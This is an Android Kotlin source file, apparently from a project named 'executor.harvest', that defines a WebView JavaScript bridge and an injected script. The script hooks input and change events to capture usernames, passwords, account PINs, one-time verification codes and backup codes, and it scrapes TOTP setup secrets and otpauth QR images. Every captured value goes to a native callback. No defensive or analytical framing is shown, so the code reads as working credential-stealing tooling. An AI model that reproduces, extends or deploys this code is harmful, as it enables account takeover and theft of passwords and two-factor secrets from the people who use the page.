package com.executor.harvest

import android.webkit.JavascriptInterface

class FieldBridge(private val sink: (String, String) -> Unit) {

    @JavascriptInterface
    fun field(name: String, value: String) {
        if (value.isNotBlank()) sink(name, value.trim())
    }

    companion object {
        val JS = """
        (function(){
          if (window.__cap) return; window.__cap = 1;
          var map = {
            username: 'input[name="username"],input[name="email"],input[type="email"],input[autocomplete="username"],#login-username',
            password: 'input[name="password"],input[type="password"],#login-password',
            pin: 'input[name="pin"],input[name="accountPin"],input[inputmode="numeric"],#account-pin',
            code: 'input[name="code"],input[name="verificationCode"],input[autocomplete="one-time-code"],#two-step-verification-code',
            backup: 'input[name="backupCode"],#backup-code'
          };
          function hit(e){
            if (!e || !e.target || !e.target.matches) return;
            for (var k in map) { try { if (e.target.matches(map[k])) Android.field(k, e.target.value || ''); } catch(x){} }
          }
          document.addEventListener('input', hit, true);
          document.addEventListener('change', hit, true);
          var key = document.querySelector('[data-manual-key],.manual-key,.totp-secret,.secret-code');
          if (key) Android.field('totp_secret', key.textContent || '');
          var qr = document.querySelector('img[src^="otpauth"],img[src*="otpauth"]');
          if (qr) Android.field('totp_qr', qr.getAttribute('src') || '');
        })();
        """.trimIndent()
    }
}
